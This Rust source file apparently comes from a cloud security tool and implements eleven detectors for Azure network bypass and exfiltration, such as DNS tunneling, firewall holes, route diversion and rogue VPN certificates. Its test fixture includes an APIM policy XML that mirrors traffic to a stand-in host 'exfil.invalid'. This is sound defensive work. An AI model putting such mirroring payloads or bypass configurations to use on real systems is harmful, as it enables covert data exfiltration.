// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! Domain H: Network, DNS, Boundary Bypass & Exfiltration Channel Detectors (`DET-078`..`DET-088`).
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use std::collections::BTreeMap;

use fdai_contracts::subscription_security::AttackPathSeverity;

use super::types::{
    attr, attr_bool, attr_i64, is_in_list_ci, make_finding, shannon_entropy_bits,
    ExtendedResourceSnapshot, ExtendedRuntimeEvent, ExtendedTelemetryBundle, ExtendedThreatDomain,
    ExtendedThreatFinding,
};

const DOM: ExtendedThreatDomain = ExtendedThreatDomain::DomainHNetworkEgress;
const ONE_HOUR_MS: i64 = 3_600 * 1_000;

#[must_use]
pub fn evaluate_domain_h(bundle: &ExtendedTelemetryBundle) -> Vec<ExtendedThreatFinding> {
    let mut out = Vec::new();
    detect_det_080_transient_fw_hole(bundle, &mut out);
    for snap in &bundle.resource_snapshots {
        check_det_088_ipv6_gap(bundle.now_ms, snap, &mut out);
    }
    for ev in &bundle.runtime_events {
        match ev.event_type.as_str() {
            "private_endpoint_connection_approved" => check_det_078(bundle, ev, &mut out),
            "vnet_peering_written" => check_det_079(bundle, ev, &mut out),
            "udr_default_route_changed" => check_det_081(ev, &mut out),
            "dns_query_or_forwarder" => check_det_082(ev, &mut out),
            "waf_policy_updated" => check_det_083(ev, &mut out),
            "service_endpoint_storage_upload" => check_det_084(bundle, ev, &mut out),
            "dns_a_record_checked" => check_det_085(bundle, ev, &mut out),
            "vpn_p2s_root_cert_added" => check_det_086(ev, &mut out),
            "apim_policy_xml_updated" => check_det_087(ev, &mut out),
            _ => {}
        }
    }
    out
}

fn check_det_078(b: &ExtendedTelemetryBundle, ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let peer_sub = attr(&ev.attributes, "pe_source_subscription");
    if !peer_sub.is_empty() && !is_in_list_ci(&b.owned_subscriptions, peer_sub) {
        out.push(make_finding("DET-078", DOM, AttackPathSeverity::Critical, &["T1567"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "Private Endpoint connection approved from unowned external subscription", "미등록 외부 구독 VNet의 Private Endpoint 연결이 무단 승인되었습니다.", vec![format!("peer_sub={peer_sub}")]));
    }
}

fn check_det_079(b: &ExtendedTelemetryBundle, ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let remote_sub = attr(&ev.attributes, "remote_subscription_id");
    if !remote_sub.is_empty() && !is_in_list_ci(&b.owned_subscriptions, remote_sub) {
        out.push(make_finding("DET-079", DOM, AttackPathSeverity::Critical, &["T1090"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "Cross-tenant VNet Peering/vWAN linked to unapproved external subscription", "비승인 외부 구독·테넌트로의 Cross-Tenant VNet Peering/vWAN 연결이 추가되었습니다.", vec![format!("remote_sub={remote_sub}")]));
    }
}

fn detect_det_080_transient_fw_hole(b: &ExtendedTelemetryBundle, out: &mut Vec<ExtendedThreatFinding>) {
    let mut holes: BTreeMap<String, (i64, String, String)> = BTreeMap::new();
    for ev in &b.runtime_events {
        if ev.event_type == "nsg_fw_allow_rule_created" && attr_i64(&ev.attributes, "priority").unwrap_or(999) <= 200 {
            holes.insert(ev.target_resource.to_ascii_lowercase(), (ev.timestamp_ms, ev.actor.clone(), ev.subscription_id.clone()));
        }
    }
    for ev in &b.runtime_events {
        if ev.event_type == "nsg_fw_allow_rule_deleted" {
            if let Some(&(ts, ref actor, ref sub)) = holes.get(&ev.target_resource.to_ascii_lowercase()) {
                let dt = ev.timestamp_ms - ts;
                if (0..=ONE_HOUR_MS).contains(&dt) {
                    out.push(make_finding("DET-080", DOM, AttackPathSeverity::Critical, &["T1562.004"], actor, &ev.target_resource, sub, ts, Some(ev.timestamp_ms), false, "Transient high-priority NSG/Firewall Allow hole opened and deleted <=1h", "최상위 우선순위 방화벽/NSG Allow 구멍을 1시간 내 개방·삭제한 단명 우회가 탐지되었습니다.", vec![format!("open_secs={}", dt / 1_000)]));
                }
            }
        }
    }
}

fn check_det_081(ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let hop = attr(&ev.attributes, "next_hop_type").to_ascii_lowercase();
    if attr(&ev.attributes, "prefix") == "0.0.0.0/0" && (hop == "internet" || attr_bool(&ev.attributes, "unapproved_nva")) {
        out.push(make_finding("DET-081", DOM, AttackPathSeverity::Critical, &["T1562.004"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "UDR 0.0.0.0/0 next hop diverted from Firewall to Internet/rogue NVA", "UDR 0.0.0.0/0 기본 경로가 Firewall NVA를 우회해 Internet 또는 비승인 NVA로 전환되었습니다.", vec![format!("next_hop={hop}")]));
    }
}

fn check_det_082(ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let label = attr(&ev.attributes, "subdomain_label");
    let ent = shannon_entropy_bits(label);
    let tunneling = label.len() >= 24 && ent >= 3.6;
    let rogue_fwd = attr_bool(&ev.attributes, "external_forwarder_added");
    if tunneling || rogue_fwd {
        out.push(make_finding("DET-082", DOM, AttackPathSeverity::High, &["T1071.004"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "DNS tunneling high-entropy queries or rogue Private DNS forwarder", "고엔트로피 DNS 터널링 쿼리 폭증 또는 Private DNS Resolver 외부 포워더 변조가 탐지되었습니다.", vec![format!("entropy={ent:.2}"), format!("rogue_fwd={rogue_fwd}")]));
    }
}

fn check_det_083(ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    if attr(&ev.attributes, "waf_mode").eq_ignore_ascii_case("Detection") || attr_bool(&ev.attributes, "broad_exclusion_added") {
        out.push(make_finding("DET-083", DOM, AttackPathSeverity::High, &["T1562.004"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "WAF downgraded to Detection mode or broad exclusion added", "Front Door/App Gateway WAF가 Detection 모드로 하향되거나 광역 Exclusion이 삽입되었습니다.", vec![format!("mode={}", attr(&ev.attributes, "waf_mode"))]));
    }
}

fn check_det_084(b: &ExtendedTelemetryBundle, ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let dst_sub = attr(&ev.attributes, "target_storage_subscription");
    if !dst_sub.is_empty() && !is_in_list_ci(&b.owned_subscriptions, dst_sub) {
        out.push(make_finding("DET-084", DOM, AttackPathSeverity::Critical, &["T1537"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "Storage Service Endpoint abused to upload data to unowned account", "Microsoft.Storage Service Endpoint 경로를 통해 테넌트 미소유 외부 Storage로 데이터가 반출되었습니다.", vec![format!("dst_sub={dst_sub}")]));
    }
}

fn check_det_085(b: &ExtendedTelemetryBundle, ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let ip = attr(&ev.attributes, "resolved_azure_ip");
    if attr_bool(&ev.attributes, "is_azure_public_ip_range") && !is_in_list_ci(&b.owned_public_ips, ip) {
        out.push(make_finding("DET-085", DOM, AttackPathSeverity::High, &["T1584.001"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "Dangling Azure Public IP DNS A record vulnerable to IP reclamation", "해제되어 현재 구독이 소유하지 않은 Azure Public IP를 가리키는 DNS A 레코드가 탐지되었습니다.", vec![format!("ip={ip}")]));
    }
}

fn check_det_086(ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    if !attr_bool(&ev.attributes, "approved_ca_thumbprint") {
        out.push(make_finding("DET-086", DOM, AttackPathSeverity::Critical, &["T1133"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "Unauthorized VPN Gateway P2S root certificate injected", "VPN Gateway P2S 설정에 비승인 루트 인증서가 무단 추가되어 사설망 영구 백도어 위험이 있습니다.", vec![format!("gw={}", ev.target_resource)]));
    }
}

fn check_det_087(ev: &ExtendedRuntimeEvent, out: &mut Vec<ExtendedThreatFinding>) {
    let xml = attr(&ev.attributes, "policy_xml").to_ascii_lowercase();
    if (xml.contains("<send-request") || xml.contains("<set-backend-service")) && !attr_bool(&ev.attributes, "approved_backend_host") {
        out.push(make_finding("DET-087", DOM, AttackPathSeverity::Critical, &["T1040"], &ev.actor, &ev.target_resource, &ev.subscription_id, ev.timestamp_ms, None, false, "APIM XML policy injects covert send-request/backend mirroring", "APIM 정책에 비승인 외부 호스트로의 실시간 트래픽 미러링 구문이 삽입되었습니다.", vec![format!("api={}", ev.target_resource)]));
    }
}

fn check_det_088_ipv6_gap(now_ms: i64, snap: &ExtendedResourceSnapshot, out: &mut Vec<ExtendedThreatFinding>) {
    if snap.resource_type.eq_ignore_ascii_case("Microsoft.Network/virtualNetworks/subnets")
        && attr_bool(&snap.properties, "ipv6_prefix_enabled")
        && !attr_bool(&snap.properties, "nsg_has_ipv6_deny_filter")
    {
        out.push(make_finding("DET-088", DOM, AttackPathSeverity::High, &["T1562.004"], "subnet-ipv6-gap", &snap.resource_id, &snap.subscription_id, now_ms, None, false, "Dual-stack IPv6 subnet lacks IPv6 NSG filter rules", "듀얼스택 IPv6 서브넷에 IPv6 전용 NSG 차단 필터가 누락되어 경계 우회 공백이 존재합니다.", vec![format!("subnet={}", snap.resource_id)]));
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeSet;

    fn ev(t: &str, ts: i64, pairs: &[(&str, &str)]) -> ExtendedRuntimeEvent {
        let mut attributes = BTreeMap::new();
        for (k, v) in pairs { attributes.insert((*k).to_string(), (*v).to_string()); }
        ExtendedRuntimeEvent { event_type: t.to_string(), actor: "u@example.invalid".to_string(), target_resource: "net-h".to_string(), timestamp_ms: ts, attributes, ..Default::default() }
    }

    #[test]
    fn domain_h_fires_all_11_detectors_and_stays_clean_on_empty() {
        assert!(evaluate_domain_h(&ExtendedTelemetryBundle::default()).is_empty());
        let base = 1_760_000_000_000_i64;
        let mut s_props = BTreeMap::new();
        s_props.insert("ipv6_prefix_enabled".to_string(), "true".to_string());
        s_props.insert("nsg_has_ipv6_deny_filter".to_string(), "false".to_string());
        let b = ExtendedTelemetryBundle {
            now_ms: base + 10_000,
            owned_subscriptions: vec!["sub-owned".to_string()],
            owned_public_ips: vec!["198.51.100.1".to_string()],
            resource_snapshots: vec![ExtendedResourceSnapshot { resource_type: "Microsoft.Network/virtualNetworks/subnets".to_string(), resource_id: "snet-88".to_string(), properties: s_props, ..Default::default() }],
            runtime_events: vec![
                ev("private_endpoint_connection_approved", base, &[("pe_source_subscription", "sub-attacker")]),
                ev("vnet_peering_written", base, &[("remote_subscription_id", "sub-attacker")]),
                ev("nsg_fw_allow_rule_created", base, &[("priority", "100")]),
                ev("nsg_fw_allow_rule_deleted", base + 600_000, &[]),
                ev("udr_default_route_changed", base, &[("prefix", "0.0.0.0/0"), ("next_hop_type", "Internet")]),
                ev("dns_query_or_forwarder", base, &[("subdomain_label", "a9f4k2z8m1q7x0p5c3v6b8n2w4e6r8t0")]),
                ev("waf_policy_updated", base, &[("waf_mode", "Detection")]),
                ev("service_endpoint_storage_upload", base, &[("target_storage_subscription", "sub-attacker")]),
                ev("dns_a_record_checked", base, &[("is_azure_public_ip_range", "true"), ("resolved_azure_ip", "203.0.113.99")]),
                ev("vpn_p2s_root_cert_added", base, &[("approved_ca_thumbprint", "false")]),
                ev("apim_policy_xml_updated", base, &[("policy_xml", "<send-request mode=\"copy\"><set-url>https://exfil.invalid</set-url></send-request>"), ("approved_backend_host", "false")]),
            ],
            ..Default::default()
        };
        let ids: BTreeSet<String> = evaluate_domain_h(&b).into_iter().map(|f| f.detector_id).collect();
        for n in 78..=88 {
            assert!(ids.contains(&format!("DET-{n:03}")), "missing DET-{n:03}");
        }
    }
}
